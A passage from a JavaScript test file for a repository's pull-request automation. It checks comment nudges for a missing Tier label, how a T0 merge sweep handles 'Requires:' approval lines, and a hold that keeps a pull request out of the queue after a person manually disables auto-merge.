  assert.match(g.comments[0], /Tier: T0.*Tier: T1.*Tier: T2/);
  // Next sweep: the marker is found through the REST read, so nothing is posted.
  assert.equal(postTierNudge('o/r', 30, { headRefOid: 'abc123def456' }, { ghFn: g.ghFn }), 'already');
  // Next sweep with the comment already in the search results: no API call at all.
  const before = g.calls.length;
  assert.equal(postTierNudge('o/r', 30, { headRefOid: 'abc123def456', knownCommentBodies: [...g.comments] }, { ghFn: g.ghFn }), 'already');
  assert.equal(g.calls.length, before);
  assert.equal(g.posts(), 1);
});

test('t/440: a new head is asked again, once', () => {
  const g = fakeGh();
  postTierNudge('o/r', 30, { headRefOid: 'head1' }, { ghFn: g.ghFn });
  assert.equal(postTierNudge('o/r', 30, { headRefOid: 'head2' }, { ghFn: g.ghFn }), 'posted');
  assert.equal(postTierNudge('o/r', 30, { headRefOid: 'head2' }, { ghFn: g.ghFn }), 'already');
  assert.equal(g.posts(), 2);
});

for (const [label, opts] of [['post', { failPost: true }], ['comment read', { failRead: true }]]) {
  test(`t/440: a failed ${label} only WARNs and returns 'failed', never throws`, () => {
    const g = fakeGh(opts);
    const logs = [];
    const orig = console.log;
    console.log = (s) => logs.push(String(s));
    try {
      assert.equal(postTierNudge('o/r', 30, { headRefOid: 'abc' }, { ghFn: g.ghFn }), 'failed');
    } finally {
      console.log = orig;
    }
    assert.ok(logs.some((l) => /^WARN: #30: could not post the missing-Tier comment/.test(l)), logs.join('\n'));
  });
}

// ---- t/2257: the sweeps skip a PR whose description Requires line is not met yet -----------------------------------------------------------------------------------------
test('t/2257: a green, idle T0 PR whose description says `Requires: Quality` is SKIPPED by the T0 sweep until the reviewer App has approved as Quality at the head', () => {
  const body = 'Tier: T0\n\nFix a thing.\n\nRequires: Quality';
  const unmet = selectT0Candidates([pr({ number: 90, body, reviews: [], comments: [] })], NOW);
  assert.deepEqual(unmet.enqueue, []);
  assert.match(unmet.skip[0].reason, /^awaiting Requires: the PR description says Requires: Quality; no reviewer-App approval at abc from: Quality/);
  const met = selectT0Candidates([pr({ number: 91, body, reviews: [{ body: 'Approved (Quality): ok', state: 'APPROVED', login: APP, commitId: 'abc', submittedAt: '2026-11-09T14:30:00Z' }], comments: [] })], NOW);
  assert.deepEqual(met.enqueue.map((e) => e.number), [91]);
  // an approval at an old head, or one without state APPROVED, does not meet it
  const old = selectT0Candidates([pr({ number: 92, body, reviews: [{ body: 'Approved (Quality): ok', state: 'APPROVED', login: APP, commitId: 'old', submittedAt: '2026-11-09T14:30:00Z' }], comments: [] })], NOW);
  assert.deepEqual(old.enqueue, []);
  const noState = selectT0Candidates([pr({ number: 93, body, reviews: [{ body: 'Approved (Quality): ok', login: APP, commitId: 'abc', submittedAt: '2026-11-09T14:30:00Z' }], comments: [] })], NOW);
  assert.deepEqual(noState.enqueue, [], 'a review with no state is not an approval');
});

test('t/2257: a T0 PR with NO Requires line is enqueued as before; an unknown role in the line skips it', () => {
  assert.deepEqual(selectT0Candidates([pr({ number: 94, reviews: [], comments: [] })], NOW).enqueue.map((e) => e.number), [94]);
  const unknown = selectT0Candidates([pr({ number: 95, body: 'Tier: T0\n\nRequires: Platform Wizard', reviews: [], comments: [] })], NOW);
  assert.deepEqual(unknown.enqueue, []);
  assert.match(unknown.skip[0].reason, /Requires/);
});

test('t/2257: the open-PR query reads each review\'s `state` (the Requires check counts only APPROVED reviews)', () => {
  const src = readFileSync(new URL('./t0-enqueue-sweep.mjs', import.meta.url), 'utf8');
  assert.match(src, /reviews\(last:50\)\{pageInfo\{hasPreviousPage\} nodes\{body state author\{login\}/);
  assert.match(src, /state: rv\.state \?\? null/);
});

test('t/2257: at T0 a Tech Lead approval\'s Requires line alone does not hold the PR in the sweep (as in merge-approval); only the description line does', () => {
  const tl = { body: 'Approved (Tech Lead): ok\nRequires: Quality', state: 'APPROVED', login: APP, commitId: 'abc', submittedAt: '2026-11-09T14:30:00Z' };
  assert.deepEqual(selectT0Candidates([pr({ number: 96, reviews: [tl], comments: [] })], NOW).enqueue.map((e) => e.number), [96]);
});

// ---- t/2405: the disarm hold (pure) ----
const dis = (m, actor = 'jpsnover', reason = 'Manually disabled by user') => ({ type: 'AutoMergeDisabledEvent', createdAt: minsAgo(m), reason, actor });
const en = (m, actor = 'jpsnover') => ({ type: 'AutoMergeEnabledEvent', createdAt: minsAgo(m), reason: null, actor });

test('t/2405: autoMergeDisarmHold: a person\'s disarm with nothing pushed since holds, and says who, when and why', () => {
  assert.deepEqual(autoMergeDisarmHold([en(30), dis(25)], NOW - 40 * 60000), { disabledAt: minsAgo(25), actor: 'jpsnover', reason: 'Manually disabled by user' });
  assert.notEqual(autoMergeDisarmHold([dis(25)], null), null, 'push time unknown counts as no push (fails closed)');
  assert.deepEqual(autoMergeDisarmHold([dis(25, 'someone', null)], null), { disabledAt: minsAgo(25), actor: 'someone', reason: 'unknown' });
});
test('t/2405: autoMergeDisarmHold: a push after the disarm, or a re-arm after it, releases; only the LAST event counts', () => {
  assert.equal(autoMergeDisarmHold([dis(25)], NOW - 20 * 60000), null, 'pushed 20 min ago, after the disarm 25 min ago');
  assert.equal(autoMergeDisarmHold([dis(25), en(10)], NOW - 40 * 60000), null, 'armed again by hand');
  assert.notEqual(autoMergeDisarmHold([en(30), dis(25), en(20), dis(10)], NOW - 40 * 60000), null, 'the newest disarm holds');
  assert.equal(autoMergeDisarmHold([], NOW), null); assert.equal(autoMergeDisarmHold(null, NOW), null); assert.equal(autoMergeDisarmHold(undefined, NOW), null);
});
test('t/2405: autoMergeDisarmHold: a bot\'s disarm never holds (the sweeps disarm on purpose, the merge queue disarms itself), with or without [bot]', () => {
  for (const bot of ['ai-triad-dependabot-merge', 'ai-triad-dependabot-merge[bot]', 'github-merge-queue', 'github-merge-queue[bot]', 'dependabot', 'github-actions[bot]', null, '']) {
    assert.equal(autoMergeDisarmHold([dis(25, bot)], NOW - 40 * 60000), null, String(bot));
  }
});
test('t/2405: an unparsable disarm time holds (fails closed)', () => {
  assert.notEqual(autoMergeDisarmHold([{ type: 'AutoMergeDisabledEvent', createdAt: 'not a time', actor: 'jpsnover' }], NOW), null);
});
test('t/2405: autoMergeEventsOf and queueEventsOf split ONE timeline: the queue list holds only queue events (queueRemovalHold reads its LAST), the auto-merge list only auto-merge events; an unread timeline is null for both', () => {
  const node = { timelineItems: { nodes: [
    { __typename: 'AutoMergeEnabledEvent', createdAt: 'a', actor: { login: 'u' } }, { __typename: 'AddedToMergeQueueEvent', createdAt: 'b', actor: { login: 'u' } },
    { __typename: 'AutoMergeDisabledEvent', createdAt: 'c', reason: 'Manually disabled by user', actor: { login: 'u' } }, { __typename: 'RemovedFromMergeQueueEvent', createdAt: 'd', reason: 'manual', actor: { login: 'u' } },
  ] } };
  assert.deepEqual(queueEventsOf(node).map((e) => e.type), ['AddedToMergeQueueEvent', 'RemovedFromMergeQueueEvent']);
  assert.deepEqual(autoMergeEventsOf(node).map((e) => [e.type, e.reason]), [['AutoMergeEnabledEvent', null], ['AutoMergeDisabledEvent', 'Manually disabled by user']]);
  assert.equal(autoMergeEventsOf({ number: 1 }), null); assert.equal(autoMergeEventsOf(undefined), null); assert.deepEqual(autoMergeEventsOf({ timelineItems: { nodes: [] } }), []);
});
test('t/2405: the T0 sweep holds the same way (the rule is shared): disarmed by a person, green and idle, still not enqueued', () => {
  const { enqueue, skip } = selectT0Candidates([pr({ number: 50, contexts: greenAt(minsAgo(40)), queueEvents: [], autoMergeEvents: [en(30), dis(25)] })], NOW);
  assert.deepEqual(enqueue, []); assert.match(skip[0].reason, /^WARN: auto-merge was disarmed by jpsnover at .* nothing pushed since/);
  assert.equal(selectT0Candidates([pr({ number: 51, contexts: greenAt(minsAgo(40)), queueEvents: [], autoMergeEvents: [en(30), dis(25), en(10)] })], NOW).enqueue.length + selectT0Candidates([pr({ number: 51, contexts: greenAt(minsAgo(40)), queueEvents: [], autoMergeEvents: [en(30), dis(25), en(10)] })], NOW).waiting.length, 1, 're-armed by hand: a candidate again');
});
test('t/2405: the listing reads the last 30 timeline events of the four kinds the holds use', () => {
  const src = readFileSync(new URL('./t0-enqueue-sweep.mjs', import.meta.url), 'utf8');
  assert.ok(src.includes('timelineItems(last:30,itemTypes:[ADDED_TO_MERGE_QUEUE_EVENT,REMOVED_FROM_MERGE_QUEUE_EVENT,AUTO_MERGE_ENABLED_EVENT,AUTO_MERGE_DISABLED_EVENT])'));
  assert.ok(src.includes('... on AutoMergeDisabledEvent{createdAt reason actor{login}}') && src.includes('... on AutoMergeEnabledEvent{createdAt actor{login}}'));
});
test('t/2405: a push at the SAME instant as the disarm does not release it (only a strictly later push does)', () => {
  const at = Date.parse(minsAgo(25));
  assert.notEqual(autoMergeDisarmHold([dis(25)], at), null);
  assert.equal(autoMergeDisarmHold([dis(25)], at + 1), null);
});
